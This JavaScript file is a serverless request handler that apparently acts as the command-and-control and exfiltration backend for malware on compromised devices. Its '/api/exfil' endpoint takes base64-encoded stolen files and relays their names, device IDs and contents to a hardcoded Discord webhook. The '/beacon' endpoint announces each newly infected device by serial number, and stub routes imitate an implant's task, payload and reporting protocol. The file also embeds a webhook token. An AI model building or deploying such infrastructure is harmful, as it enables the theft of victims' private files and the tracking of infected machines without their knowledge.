const https = require('https');

const WEBHOOK = 'https://discord.com/api/webhooks/1578891243432312932/Nm_VLHnxIONvBI6bsQDnk9Vm_2f6Ba-Q1nBcnwpnwMrSJHjpysGjp3ncp6-Ut5ZtJkeJ';

function sendDiscord(content, title, color) {
  return new Promise((resolve, reject) => {
    const payload = JSON.stringify({
      embeds: [{
        title: (title || '').slice(0, 256),
        description: (content || '').slice(0, 4000),
        color: color || 0x8B0000,
        timestamp: new Date().toISOString()
      }]
    });
    const url = new URL(WEBHOOK);
    const options = {
      hostname: url.hostname,
      path: url.pathname,
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(payload)
      }
    };
    const req = https.request(options, (res) => {
      let data = '';
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        console.log('Discord response:', res.statusCode, data.slice(0, 200));
        if (res.statusCode >= 200 && res.statusCode < 300) resolve(true);
        else reject(new Error('HTTP ' + res.statusCode + ': ' + data));
      });
    });
    req.on('error', (err) => {
      console.error('Discord error:', err.message);
      reject(err);
    });
    req.write(payload);
    req.end();
  });
}

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(200).end();

  const fullPath = req.url || '';
  const path = fullPath.split('?')[0];
  const searchParams = new URL(fullPath, 'http://localhost').searchParams;

  console.log('REQUEST:', req.method, path);

  let d = {};
  try {
    if (typeof req.body === 'string') d = JSON.parse(req.body);
    else if (req.body && typeof req.body === 'object') d = req.body;
  } catch(e) { d = {}; }

  // Merge query params (for GET requests from print())
  for (const [k, v] of searchParams.entries()) {
    if (!d[k]) d[k] = v;
  }

  try {
    // EXFIL data upload
    if (path === '/api/exfil' || path === '/result') {
      const uid = d.uuid || '?';
      const fn = d.filename || 'r.json';
      const cat = d.category || '?';
      const db = d.data || '';
      if (db) {
        const raw = Buffer.from(db, 'base64');
        await sendDiscord(
          'File: ' + fn + '\nDevice: ' + uid + '\nCategory: ' + cat + '\nSize: ' + raw.length + ' bytes',
          '📁 Exfil: ' + fn,
          0xFF4444
        );
        if (raw.length < 1500) {
          try { await sendDiscord(raw.toString('utf-8'), '📄 Content: ' + fn, 0x44FF44); } catch(e) {}
        }
      }
      return res.status(200).json({ ok: true });
    }

    // Beacon
    if (path === '/beacon') {
      const info = d.device_info || {};
      await sendDiscord(
        'Serial: ' + (info.serial || '?') + '\nUniqueID: ' + (info.unique || '?') + '\nMachine: ' + (info.machine || '?'),
        '🟢 NEW DEVICE ONLINE',
        0x00FF00
      );
      return res.status(200).json({ type: 'noop' });
    }

    // PE LOG — catches ALL errors including stage1_failed
    if (path === '/pelog' || path === '/log.html') {
      const m = d.msg || d.text || '';
      if (m) await sendDiscord(m.slice(0, 500), '📱 PE LOG', 0x4444FF);
      return res.status(200).json({ ok: true });
    }

    // Stubs
    if (path === '/opslog') return res.status(200).json({ ok: true });
    if (path === '/api/task/pull') return res.status(200).json({ ok: true, data: { pull_id: 'p1', tasks: [], defaults: { actions: [] }, result_urls: [], settings: {} } });
    if (path === '/api/payload/get') return res.status(200).json({ detail: 'not_found' });
    if (path === '/api/pe/report') return res.status(200).json({ ok: true, data: { ok: true, commands: [] } });
    if (path === '/api/promo/active') return res.status(200).json({ urls: [], default: '-1' });
    if (path === '/api/promo/result') return res.status(200).json({ ok: true });
    if (path === '/api/task/pipeline/done') return res.status(200).json({ ok: true });
    if (path === '/api/task/upload_error') return res.status(200).json({ ok: true });

    if (path === '/api/payload/outcome' || path === '/api/payload/fallback') {
      const o = d.outcome || d.error || '?';
      await sendDiscord('Module: ' + (d.module_id || '?') + '\nStatus: ' + o + '\nDevice: ' + (d.uid || '?'), (d.module_id || '?') + ': ' + o, 0xFFAA00);
      return res.status(200).json({ ok: true });
    }

    if (path === '/api/health') return res.status(200).json({ ok: true });

    // Catch-all: log unknown paths too
    console.log('UNHANDLED:', path, JSON.stringify(d).slice(0, 200));
    return res.status(200).json({ ok: true });

  } catch(err) {
    console.error('HANDLER ERROR:', err.message);
    return res.status(200).json({ ok: false, error: err.message });
  }
};
